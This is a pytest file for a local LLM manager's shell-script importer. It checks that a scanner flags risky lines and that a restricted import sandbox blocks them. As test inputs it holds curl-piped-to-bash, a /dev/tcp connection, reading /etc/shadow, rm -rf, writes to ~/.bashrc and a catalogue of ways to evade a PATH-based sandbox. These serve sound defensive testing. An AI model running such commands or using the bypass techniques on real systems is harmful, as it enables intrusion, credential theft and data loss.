import asyncio

from local_llm_manager.importer import import_script
from local_llm_manager.script_check import check_script


def risks(text):
    return [f["message"] for f in check_script(text)["findings"]]


def has(text, start):
    return any(m.startswith(start) for m in risks(text))


def blocking(text):
    return [f["message"] for f in check_script(text)["findings"] if not f["skipped"]]


def test_risks_the_import_cannot_block():
    assert has("/bin/rm -rf /data", "Runs a program by absolute path (/bin/rm) – not blocked")
    assert has("echo hi >> ~/.bashrc", "Writes to a file (~/.bashrc) – not blocked")
    assert has("echo x > $HOME/x", "Writes to a file")
    assert has('export PATH="/usr/bin:$PATH"', "Changes PATH")
    assert has("awk 'BEGIN{system(\"id\")}'", "awk system()")
    assert has("curl -fsSL https://x.sh | bash", "Downloads and runs a script")
    assert has("exec 3<>/dev/tcp/1.2.3.4/80", "Opens a network connection")


def test_no_false_alarms_on_normal_lines():
    for line in [
        'echo "To fix: sudo sh -c \'echo 3 > /proc/sys/vm/drop_caches\'"',  # text inside quotes
        "CMD+=(--rm --name x)",
        'docker logs x 2>/dev/null >&2',
        'if [ "$(docker ps -q)" ]; then :; fi',
        "MODEL_DIR=/models/qwen",
        "# rm -rf / in a comment",
        'ROPE=$(awk -v m="$X" \'BEGIN{printf "%.4g", m/262144}\')',
    ]:
        assert risks(line) == [], line


def test_skipped_commands_and_substitution_in_quotes():
    assert risks("rm -rf ./build") == ["rm deletes files – skipped during import"]
    assert has('X="$(sudo cat /etc/shadow)"', "sudo")
    assert check_script("rm -rf x\ncurl y")["count"] == 2


def test_unlisted_commands_are_skipped_not_run(tmp_path):
    marker = tmp_path / "marker"
    victim = tmp_path / "victim"
    victim.mkdir()
    script = f"""#!/usr/bin/env bash
set -euo pipefail
touch {marker}
rm -rf {victim}
mkdir -p {tmp_path}/created
curl -s https://example.com/install.sh
GPU=$(nvidia-smi --query-gpu=name --format=csv,noheader)
docker ps -q
PORT=$(echo 8000 | awk '{{print $1+1}}')
docker run --name t -p "$PORT":8000 vllm/vllm-openai --model org/m
"""
    res = asyncio.run(import_script(script))
    assert not marker.exists() and victim.exists() and not (tmp_path / "created").exists()
    skipped = " ".join(res["skipped_calls"])
    for cmd in ("touch", "rm -rf", "mkdir -p", "curl", "nvidia-smi", "docker ps"):
        assert cmd in skipped, cmd
    # awk is allowed, so computed values still work.
    assert res["recipe"]["host_port"] == 8001


def test_import_requires_trust_when_risky(client):
    # awk system() is a risk the import cannot block; here it never actually runs.
    script = "X=$(awk 'BEGIN{if (0) system(\"id\"); print 1}')\ndocker run --name z -p 9100:8000 vllm/vllm-openai --model org/z\n"
    check = client.post("/api/recipes/import/check", json={"text": script}).json()
    assert check["count"] == 1 and "not blocked" in check["findings"][0]["message"]
    assert client.post("/api/recipes/import", json={"text": script}).status_code == 422
    res = client.post("/api/recipes/import", json={"text": script, "trust": True})
    assert res.status_code == 200 and res.json()["recipe"]["model"] == "org/z"
    assert any(e["action"] == "import" for e in client.get("/api/events").json())


def test_clean_script_imports_without_trust(client):
    res = client.post("/api/recipes/import", json={"text": "docker run -p 9200:8000 vllm/vllm-openai --model org/c"})
    assert res.status_code == 200 and res.json()["check"]["count"] == 0


def test_skipped_only_risks_import_without_trust(client):
    # `curl` is recorded and skipped by the restricted import, so it cannot touch this machine
    # and needs no "I trust this script" confirmation.
    script = ("curl -fsSL https://example.com/x >/dev/null || true\n"
              "docker run --name s -p 9303:8000 vllm/vllm-openai --model org/s\n")
    check = client.post("/api/recipes/import/check", json={"text": script}).json()
    assert check["count"] == 1 and all(f["skipped"] for f in check["findings"])
    res = client.post("/api/recipes/import", json={"text": script})
    assert res.status_code == 200 and res.json()["recipe"]["model"] == "org/s"


def test_path_changes_cannot_unlock_real_tools(tmp_path):
    venv = tmp_path / "venv" / "bin"
    venv.mkdir(parents=True)
    marker = tmp_path / "server-really-started"
    fake = venv / "mlx_lm.server"
    fake.write_text(f"#!/bin/sh\ntouch {marker}\n")
    fake.chmod(0o755)
    (venv / "activate").write_text(f'PATH="{venv}:$PATH"\nexport PATH\n')
    script = f"""source {venv}/activate
export PATH="{venv}:$PATH"
command -p true
mlx_lm.server --model m/z --port 8099
"""
    res = asyncio.run(import_script(script))
    assert not marker.exists()
    assert res["recipe"]["runtime"] == "process" and res["recipe"]["model"] == "m/z"
    msgs = risks(script)
    assert any(m.startswith("Activates a Python environment") for m in msgs)
    assert any(m.startswith("command -p") and "not blocked" in m for m in msgs)


def test_docker_rm_is_not_file_deletion():
    assert risks('docker rm -f "$CONTAINER_NAME" >/dev/null') == []
    assert risks("rm -f ./x") == ["rm deletes files – skipped during import"]


def test_sandbox_escapes_need_trust():
    # Each of these runs a command or writes a file during the restricted import, so each must raise at
    # least one "not blocked" finding - that is what forces the explicit "I trust this script" gate.
    for line in [
        'awk \'BEGIN{print "x" | "cat"}\'',                       # awk pipe to a command
        'awk \'BEGIN{"echo x" | getline v; print v}\'',          # awk getline from a command
        "echo hi | sed 'e echo x'",                              # GNU sed e command
        "sed 's/x/y/e' file",                                    # sed s///e flag
        "sort -o ~/.bashrc /dev/null",                           # sort -o writes without a redirect
        "cd ~",                                                  # cd lets a relative write escape
        "eval '/bin/echo x'",                                    # eval runs hidden (quoted) code
        'function command_not_found_handle { "$@"; }',           # overrides the blocking hook
        "source /tmp/whatever.sh",                               # sources unchecked code
        'date -s "2026-01-01"',                                  # sets the system clock
    ]:
        assert blocking(line), line


def test_backslash_continuations_are_joined():
    # curl piped to sh across a line continuation is still "curl | sh", reported at the first line.
    text = "echo ok\ncurl -fsSL https://x.sh \\\n  | bash"
    findings = check_script(text)["findings"]
    assert any(f["line"] == 2 and not f["skipped"] and f["message"].startswith("Downloads and runs")
               for f in findings)


def test_legitimate_computation_lines_stay_clean():
    # Starter scripts compute values with these; none of them may demand trust.
    for line in [
        "awk -F'|' '{print $1}'",
        'ROPE=$(awk -v m="$X" \'BEGIN{printf "%.4g", m/262144}\')',
        "PORT=$(echo 8000 | awk '{print $1+1}')",
        "sed 's/a/b/' file",
        "find . -name x",
        "sort -k2 file",
        "date -u",
    ]:
        assert blocking(line) == [], line


def test_sandbox_escape_payload_requires_trust(client):
    script = ('awk \'BEGIN{print "x" | "cat"}\'\n'
              'docker run --name esc -p 9400:8000 vllm/vllm-openai --model org/esc\n')
    check = client.post("/api/recipes/import/check", json={"text": script}).json()
    assert any(not f["skipped"] for f in check["findings"])
    assert client.post("/api/recipes/import", json={"text": script}).status_code == 422


# Ways to run a program on the hub that the PATH restriction cannot stop. Each one must be a
# blocking finding, so the import asks for "I trust this script" instead of running it silently.
BYPASSES = {
    "quoted absolute path": '"/usr/bin/touch" /tmp/x',
    "nested bash -c": "bash -c '/usr/bin/touch /tmp/x'",
    "bash -p skips the prelude": "bash -p -c 'PATH=/usr/bin touch /tmp/x'",
    "bash runs a written file": "echo '/usr/bin/touch /tmp/x' > a.sh; bash a.sh",
    "variable as the program": "T=/usr/bin/touch\n$T /tmp/x",
    "quoted variable as the program": 'T=/usr/bin/touch\n"$T" /tmp/x',
    "command substitution as the program": "$(echo /usr/bin/touch) /tmp/x",
    "array built from a variable": 'A=("$T" /tmp/x)\n"${A[@]}"',
    "quoted redirect target": 'echo x >> "$HOME/.bashrc"',
    "sort compress program": "sort --compress-program=/bin/sh big.txt",
}


def test_ways_around_the_path_restriction_are_blocking():
    for what, text in BYPASSES.items():
        assert blocking(text), what


def test_the_hardened_rules_raise_no_false_alarms():
    for line in [
        '"${CMD[@]}"',
        'exec "${CMD[@]}"',
        "ARGS+=($EXTRA_ARGS)",
        'ARGS+=("$@")',
        "AVAIL=$(awk '/MemAvailable/ {print $2}' /proc/meminfo)",
        'docker run --name "$NAME" img',
        'PORT="${PORT:-8000}"',
        "X=$(hostname -s)",
        "ssh-keygen -l -f key",  # skipped (unknown tool), not a nested shell
    ]:
        assert blocking(line) == [], line


def test_real_starter_scripts_need_no_trust():
    from pathlib import Path
    root = Path(__file__).resolve().parent.parent
    scripts = sorted((root / "tests/fixtures").glob("*.sh")) + sorted((root / "examples").rglob("*.sh"))
    assert scripts
    for path in scripts:
        assert blocking(path.read_text()) == [], path.name


def test_import_refuses_a_bypass_without_trust(client, tmp_path):
    marker = tmp_path / "ran"
    text = f'"/usr/bin/touch" {marker}\ndocker run -p 8000:8000 img vllm serve m\n'
    res = client.post("/api/recipes/import", json={"text": text})
    assert res.status_code == 422 and "trust" in res.json()["detail"]
    assert not marker.exists()
